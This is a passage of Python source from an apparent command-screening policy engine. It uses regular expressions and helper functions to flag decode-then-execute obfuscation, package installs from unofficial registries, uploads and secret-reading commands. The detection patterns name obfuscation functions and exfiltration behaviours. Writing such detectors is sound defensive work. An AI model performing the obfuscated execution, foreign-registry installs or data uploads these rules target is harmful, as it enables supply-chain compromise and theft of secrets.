    r"\batob\s*\(|Buffer\.from\s*\([^;\n]*['\"](?:base64|hex)['\"]|\bunpack1?\s*\(?\s*['\"]m|\bdecode64\b|"
    r"\bdecode_base64\b|\bbase64_decode\s*\(|\bgzinflate\s*\(|\bpack\s*\(\s*['\"]H")
_ASSIGNED = re.compile(r"(?:\b(?:const|let|var|my)\s+)?([$@]?\w+)\s*=(?!=)([^;\n]*)")


def _other_decodes_and_runs(source: str) -> bool:
    if not _OTHER_DECODES.search(source):
        return False
    decoded = [re.escape(m.group(1)) for m in _ASSIGNED.finditer(source) if _OTHER_DECODES.search(m.group(2))]
    held = re.compile(r"(?<![\w$])(?:" + "|".join(decoded) + r")(?!\w)") if decoded else None
    return any(_OTHER_DECODES.search(m.group(1)) or (held and held.search(m.group(1)))
               for m in _OTHER_RUNS.finditer(source))


def _python_decodes_and_runs(source: str) -> bool:
    from prismor.runtime.policy_engine import _DECODE_FUNCS, _obfuscated_exec_sites
    # `exec(open("setup.py").read())` runs a file anyone can open; only a
    # decode step hides the command. codecs/base64 calls are what is asked for,
    # not `subprocess.run(..., shell=True).stdout.decode()`.
    source = textwrap.dedent(source)
    hides = re.compile(r"\b(?:" + "|".join(sorted(_DECODE_FUNCS - {"decode"})) + r")\b|codecs\.decode|\[\s*::\s*-1\s*\]")
    return bool(hides.search(source)) and bool(_obfuscated_exec_sites(source))


# ── Package registries ──────────────────────────────────────────────────────
_PUBLIC_REGISTRIES = frozenset({
    "registry.npmjs.org", "registry.yarnpkg.com", "npm.jsr.io", "pypi.org", "test.pypi.org",
    "files.pythonhosted.org", "download.pytorch.org", "rubygems.org", "index.crates.io", "crates.io"})
_MANAGERS = frozenset({
    "npm", "npx", "pnpm", "pnpx", "yarn", "bun", "bunx", "pip", "pip3", "pipx", "uv", "uvx", "poetry", "gem", "cargo"})
_FETCH_VERBS = frozenset({
    "install", "i", "add", "ci", "update", "upgrade", "exec", "dlx", "x", "create", "download", "sync", "wheel", "publish"})
_REGISTRY_FLAG = re.compile(r"^(?:--(?:registry|index-url|extra-index-url|index|default-index|source)|-i|-s)$")
_REGISTRY_ENV = re.compile(
    r"(?:^|[\s;&|(])(?:(?i:npm_config_registry|yarn_npm_registry_server|yarn_registry|bun_config_registry)|"
    r"PIP_(?:EXTRA_)?INDEX_URL|UV_(?:DEFAULT_|EXTRA_)?INDEX(?:_URL)?)=[\"']?(https?://[^\s\"';&|]+)")


def _other_registry(url: str) -> bool:
    host = _host_of(url)
    if not host or _is_local(host):
        return False
    return host not in _PUBLIC_REGISTRIES or url.lower().startswith("http://")


def _installs(stage: Stage) -> bool:
    name, args = _name(stage), stage.argv[1:]
    if _INTERPRETER.match(name) and args[:2] == ["-m", "pip"]:
        name, args = "pip", args[2:]
    return name in _MANAGERS and (name in ("npx", "bunx", "pnpx", "uvx")
                                  or not _FETCH_VERBS.isdisjoint(w for w in args if not w.startswith("-")))


def _foreign_registry(stage: Stage) -> bool:
    if not _installs(stage):
        return False
    before = ""
    for word in stage.argv[1:]:
        flag, eq, value = word.partition("=")
        url = value if eq and _REGISTRY_FLAG.match(flag) else word if _REGISTRY_FLAG.match(before) else ""
        if url and re.match(r"https?://", url, re.I) and _other_registry(url):
            return True
        before = word
    return False


# A command a program starts: os.system("..."), subprocess.run(["scp", ...]), execSync(`...`)
_STARTS = r"\b(?:system|popen|Popen|run|call|check_call|check_output|getoutput|exec\w*|spawn\w*)\s*\(\s*"
_START_TEXT = re.compile(_STARTS + r"""[rbfu]?(['"`])((?:\\.|(?!\1).){1,2000})\1""")
_START_LIST = re.compile(_STARTS + r"""(?:['"][\w./-]+['"]\s*,\s*)?\[([^\]]{1,2000})\]""")
_CODE_LINE = re.compile(r"^\s*(?:[\w.]+\s*=\s*)?[\w.]*" + _STARTS)


def _started_commands(source: str) -> Iterator[str]:
    for m in _START_TEXT.finditer(source):
        yield m.group(2)
    for m in _START_LIST.finditer(source):
        yield " ".join(shlex.quote(lit.group(2)) for lit in _LITERAL.finditer(m.group(1)))


# ── The answer ──────────────────────────────────────────────────────────────

def rule_hits(command: str) -> Dict[str, str]:
    """Built-in rule id -> the statement of ``command`` that performs its act."""
    from prismor.runtime.egress import _fill_literal_vars
    hits: Dict[str, str] = {}
    # The last spelling also fills in `bash -c '... $X'`, which expanded() keeps.
    for text in dict.fromkeys(t for t in (command, expanded(command), *_fill_literal_vars(command)) if t):
        if not _WORTH_IT.search(text):
            continue
        for stages in _pipelines(text):
            shown = " | ".join(s.text for s in stages)
            if UPLOAD not in hits and _uploads(stages):
                hits[UPLOAD] = shown
            if REGISTRY not in hits and any(map(_foreign_registry, stages)):
                hits[REGISTRY] = shown
        if REGISTRY not in hits:
            m = next((m for m in _REGISTRY_ENV.finditer(text) if _other_registry(m.group(1))), None)
            if m and any(_installs(s) for stages in _pipelines(text) for s in stages):
                hits[REGISTRY] = m.group(0).strip()
        if READ not in hits:
            shown = next((" | ".join(s.text for s in stages)
                          for stages in _pipelines(_without_captures(text)) if _reads(stages)), None)
            if shown:
                hits[READ] = shown
        # A script's body reaches the engine line by line, so a line of code
        # can be the whole text.
        sources = [src for _, src in inline_programs(text)] + ([text] if _CODE_LINE.match(text) else [])
        for started in (c for src in sources for c in _started_commands(src)):
            for rule, shown in rule_hits(started).items():
                if rule in (UPLOAD, REGISTRY):
                    hits.setdefault(rule, shown)
        printed = set(inline_programs(_without_captures(text)))
        for lang, source in inline_programs(text):
            python = lang == "python"
            if DECODED_EXEC not in hits and (_python_decodes_and_runs if python else _other_decodes_and_runs)(source):
                hits[DECODED_EXEC] = f"{lang}: {source.strip()[:200]}"
            if READ not in hits and (lang, source) in printed and (_python_leaks(source) if python
                                     else _other_leaks(lang, source, bool(re.search(r"\s(?:-p|-pe|--print)\s", text)))):
                hits[READ] = f"{lang}: {source.strip()[:200]}"
    return hits
